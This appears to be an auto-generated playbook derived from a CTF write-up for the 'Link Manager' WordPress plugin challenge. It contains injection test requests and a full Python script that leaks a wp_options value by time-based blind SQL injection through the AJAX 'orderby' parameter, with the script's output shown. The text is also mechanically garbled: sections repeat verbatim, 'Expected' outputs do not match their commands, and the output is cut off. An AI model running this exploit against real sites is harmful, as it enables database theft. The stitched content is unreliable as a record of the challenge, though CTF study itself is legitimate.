# Link Manager

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A970F378E9F3C814`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-WCUS-Capture-The-Flag/Link-Manager/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Link-Manager/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

35 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

35 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Link Manager and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, git, docker

## Phases

### enumeration: Enumeration

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm..

```bash
FLAG_NAME="flag_links_data"
FLAG_VALUE="REDACTED"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
   creating: server-given/challenge-custom/link-manager/
  inflating: server-given/challenge-custom/link-manager/README.md  
  [...]
  inflating: server-given/challenge-custom/link-manager/link-manager.php  
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile  
  inflating: server-given/docker/wordpress/toolbox/Dockerfile  
  inflating: server-given/Docker
...
[...]
  wp_service_1_db:
    image: mysql:latest
    restart: always
    env_file: .env
...
[...]
install: configure

configure:
    [...]
    $(WP_CLI) option add ${FLAG_NAME} ${FLAG_VALUE}
...

### enumeration: Enumeration (command 2)

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm..

Documented artifact:
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 64

action=get_link_data&link_name=test'&order=asc&orderby=link_name

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
   creating: server-given/challenge-custom/link-manager/
  inflating: server-given/challenge-custom/link-manager/README.md  
  [...]
  inflating: server-given/challenge-custom/link-manager/link-manager.php  
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile  
  inflating: server-given/docker/wordpress/toolbox/Dockerfile  
  inflating: server-given/Docker
...
[...]
  wp_service_1_db:
    image: mysql:latest
    restart: always
    env_file: .env
...
[...]
install: configure

configure:
    [...]
    $(WP_CLI) option add ${FLAG_NAME} ${FLAG_VALUE}
...

### enumeration: Enumeration (command 3)

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm..

Documented artifact:
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 64

action=get_link_data&link_name=test\&order=asc&orderby=link_name

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
   creating: server-given/challenge-custom/link-manager/
  inflating: server-given/challenge-custom/link-manager/README.md  
  [...]
  inflating: server-given/challenge-custom/link-manager/link-manager.php  
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile  
  inflating: server-given/docker/wordpress/toolbox/Dockerfile  
  inflating: server-given/Docker
...
[...]
  wp_service_1_db:
    image: mysql:latest
    restart: always
    env_file: .env
...
[...]
install: configure

configure:
    [...]
    $(WP_CLI) option add ${FLAG_NAME} ${FLAG_VALUE}
...

### exploitation: Exploitation

Armed with the above information, we can write a solve script to exfiltrate the flag option's value! solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re
import random
from bs4 import BeautifulSoup
from binascii import hexlify
from string import ascii_letters, digits
from time import time

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.AJAX_NONCE_REGEX_PATTERN = re.compile('\'(.*)\'')
        self.AJAX_ENDPOINT = f'{self.baseUrl}/wp-admin/admin-ajax.php'
        self.AJAX_ACTION_SUBMIT_LINK = 'submit_link'
        self.AJAX_ACTION_GET_LINK_DATA = 'get_link_data'
        self.RANDOM_LINK_NAME = ''.join(random.choice(ascii_letters) for i in range(10))
        self.CHARACTER_SET = ascii_letters + digits + '{}_'
        self.COLUMN_NAME = 'option_value'
        self.TABLE_NAME = 'wp_options'
        self.FLAG_OPTION_NAME = hexlify(b'flag_links_data').decode()
        self.DELAY_TIME = 1

    def getNonce(self):
        print('[*] Getting a valid AJAX nonce...')
        soup = BeautifulSoup(self.session.get(self.baseUrl).text, 'html.parser')

        ajaxNonceVariable = soup.findAll('script')[6].text.strip()
        ajaxNonce = re.search(self.AJAX_NONCE_REGEX_PATTERN, ajaxNonceVariable).group(1)
        print(f'[+] Valid AJAX nonce: {ajaxNonce}')
        return ajaxNonce

    def createSubmitLink(self, nonce):
        print('[*] Creating a new submit link...')
        data = {
            'action': self.AJAX_ACTION_SUBMIT_LINK,
            'nonce': nonce,
            'url': 'http://example.com/',
            'name': self.RANDOM_LINK_NAME,
            'description': 'foobar'
        }
        responseStatusCode = self.session.post(self.AJAX_ENDPOINT, data=data).status_code
        if responseStatusCode != 200:
            print('[-] Unable to create a new submit link')
            exit(0)

        print(f'[+] Created a new submit link with name "{self.RANDOM_LINK_NAME}"')

    def leakFlag(self):
        print(f'[*] Leaking the flag option via blind SQL injection in AJAX action "{self.AJAX_ACTION_GET_LINK_DATA}"...')
        position = 1
        leakedCharacters = ''

        while True:
            for character in self.CHARACTER_SET:
                print(f'[*] Current leaking character: {character} at position {position}', end='\r')

                hexedCharacter = hexlify(character.encode()).decode()
                payload = f'(SELECT IF(MID( (SELECT option_value FROM wp_options WHERE option_name = <REDACTED_FLAG>) ,{position},1)=<REDACTED_FLAG>,SLEEP({self.DELAY_TIME}),NULL))'
                data = {
                    'action': self.AJAX_ACTION_GET_LINK_DATA,
                    'link_name': self.RANDOM_LINK_NAME,
                    'order': 'asc',
                    'orderby': payload
                }

                startTime = time()
                self.session.post(self.AJAX_ENDPOINT, data=data)
                endTime = time() - startTime

                if character == self.CHARACTER_SET[-1] and endTime <= 1:
                    print('\n[-] Looped through all the possible characters')
                    if len(leakedCharacters) != 0:
                        print(f'[+] Leaked characters: {leakedCharacters}')

                    exit(0)
                if endTime <= self.DELAY_TIME:
                    continue

                print(f'\n[+] Correct character {character} at position {position} | End time: {endTime}')
                position += 1
                leakedCharacters += character
                break

    def solve(self):
        ajaxNonce = self.getNonce()
        self.createSubmitLink(ajaxNonce)

        self.leakFlag()

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'http://{target_ip}:9097'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|20:00:45(HKT)]
└> python3 solve.py                                  
[*] Getting a valid AJAX nonce...
[+] Valid AJAX nonce: 1021da9893
[*] Creating a new submit link...
[+] Created a new submit link with name "bgbycaGVoe"
[*] Leaking the flag option via blind SQL injection in AJAX action "get_link_data"...
[*] Current leaking character: c at position 1
[+] Correct character c at position 1 | End time: 1.4865663051605225
[*] Current leaking character: t at position 2
[+] Correct character t at position 2 | End time: 1.4844286441802979
[*] Current leaking character: f at position 3
[+] Correct character f at position 3 | End time: 1.4852914810180664
[*] Current leaking character: { at position 4
[+] Correct character { at position 4 | End time: 1.4850826263427734
[...]
[*] Current leaking character: } at position 33
[+] Correct character } at position 33 | End time: 1.4851508140563965
[*] Current leaking

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-WCUS-Capture-The-Flag/Link-Manager/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Link-Manager/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
